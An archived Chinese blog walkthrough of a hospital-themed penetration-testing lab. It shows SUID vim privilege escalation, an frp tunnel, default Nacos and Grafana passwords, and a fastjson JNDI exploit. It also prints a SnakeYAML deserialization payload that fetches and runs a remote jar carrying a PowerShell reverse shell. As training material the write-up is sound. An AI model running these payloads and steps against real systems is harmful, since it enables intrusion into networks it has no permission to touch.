---
title: 春秋云境-Hospital
author: Potatowo
blog_name: Potatowo
blog_url: https://blog.potatowo.top/
source_url: https://blog.potatowo.top/2025/03/20/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-Hospital
published_at: '2025-03-20'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- 内网渗透
summary: 春秋云境靶场Hospital
license: 版权归原作者所有
content_hash: sha256:71a01d7943bf9a3118a57f087531e8aec09e977f8969de114b223ade61bae1fe
---

> **原文标题**：春秋云境-Hospital
> **作者 / 博客**：Potatowo（[Potatowo](https://blog.potatowo.top/)）
> **原文链接**：<https://blog.potatowo.top/2025/03/20/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-Hospital>
> **发布日期**：2025-03-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

*靶标介绍：*

在这个场景中，你将扮演一名渗透测试工程师，被派遣去测试某家医院的网络安全性。你的目标是成功获取所有服务器的权限，以评估公司的网络安全状况。该靶场共有 4 个flag，分布于不同的靶机。

尝试suid提权

```gradle
/home/app/ >find / -user root -perm -4000 -print 2>/dev/nul
/bin/sh: 1: cannot create /dev/nul: Permission denied
```

那就换个没有/dev/null的，vim

```tap
/home/app/ >find / -user root -perm -4000 -exec ls -ldb {} \;

-rwsr-sr-x 1 root root 2910952 Oct  6  2023 /usr/bin/vim.basic
-rwsr-xr-x 1 root root 67816 May 30  2023 /usr/bin/su
-rwsr-xr-x 1 root root 44784 Nov 29  2022 /usr/bin/newgrp
-rwsr-xr-- 1 root stapusr 224496 Mar 17  2022 /usr/bin/staprun
-rwsr-xr-x 1 root root 68208 Nov 29  2022 /usr/bin/passwd
-rwsr-xr-x 1 root root 88464 Nov 29  2022 /usr/bin/gpasswd
-rwsr-xr-x 1 root root 39144 May 30  2023 /usr/bin/umount
-rwsr-xr-x 1 root root 85064 Nov 29  2022 /usr/bin/chfn
-rwsr-xr-- 1 root stapusr 207832 Mar 17  2022 /usr/bin/stapbpf
-rwsr-xr-x 1 root root 166056 Apr  4  2023 /usr/bin/sudo
-rwsr-xr-x 1 root root 53040 Nov 29  2022 /usr/bin/chsh
-rwsr-xr-x 1 root root 39144 Mar  7  2020 /usr/bin/fusermount
-rwsr-xr-x 1 root root 55528 May 30  2023 /usr/bin/mount
-rwsr-xr-x 1 root root 473576 Aug  5  2023 /usr/lib/openssh/ssh-keysign
-rwsr-xr-- 1 root messagebus 51344 Oct 25  2022 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
-rwsr-xr-x 1 root root 14488 Jul  8  2019 /usr/lib/eject/dmcrypt-get-device
```

vim提权

`ssh-keygen -t rsa -b 4096 -f ~/.ssh/id_rsa`生成密钥对

wq!强行写入公钥

![](./images/01.png)

ssh使用私钥连接上，在根目录读到flag1

![](./images/02.png)

查看网络状态

![](./images/03.png)

frp搭下内网隧道

这里实际上可以不用自己的公网vps做server，这里端口是可以自由开放的，所以直接使用靶机作为server&client即可搭建通往内网的代理

![](./images/04.webp)

nacos/nacos弱口令进后台

![](./images/05.webp)

使用hessian注入内存马失效，使用yaml反序列化

<https://github.com/artsploit/yaml-payload/>

源码下载下来后修改src/artsploit/AwesomeScriptEngineFactory.java中命令执行的部分

这里用hackertools给出的powershell反弹shell

![](./images/06.webp)

![](./images/07.webp)

然后编译打包

```awk
javac src/artsploit/AwesomeScriptEngineFactory.java
jar -cvf yaml-payload.jar -C src/ .
```

将生成的yaml-payload.jar放在web1机子上，起http服务

然后在编辑配置处发布payload

```erlang-repl
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://172.30.12.5:7000/yaml-payload.jar"]
  ]]
]
```

![](./images/08.webp)

![](./images/09.png)

因为环境不出网，在第一台机子靶机起监听

收到shell，并且是system权限

![](./images/10.png)

到Administrator的用户目录下直接读取flag2

![](./images/11.webp)

或者后面看到网上有另一种普遍的做法，直接添加admin用户组的用户

然后rdp登录

![](./images/12.png)

在fscan的扫描结果中，发现了还有个236网段的8080应用，因为都叫医院后台管理平台所以之前直接忽略了，，再仔细看一眼发现和前面的那个不一样

![](./images/13.webp)

登录的时候看一眼请求，json格式

结合题目的fastjson的tag直接尝试

![](./images/14.webp)

果真

![](./images/15.webp)

在靶机上传入jndi-payload的工具，起反弹shell的服务

![](./images/16.webp)

直接打payload

![](./images/17.webp)

收到shell，在root下读到第三个flag

![](./images/18.png)

留公钥之后查看网络状态，两张网卡

前面使用web1的靶机作为server，因此这里不需要搭建双层代理那么麻烦，当然如果端口无法自由开放，必须得用自己的公网vps那就老老实实麻烦点，做个两层转发吧

![](./images/19.webp)

[http://172.30.54.12:3000/存在Grafana服务](http://172.30.54.12:3000/%E5%AD%98%E5%9C%A8Grafana%E6%9C%8D%E5%8A%A1)

![](./images/20.webp)

admin/admin登录进后台

![](./images/21.webp)

存在插件任意文件读取

![](./images/22.webp)
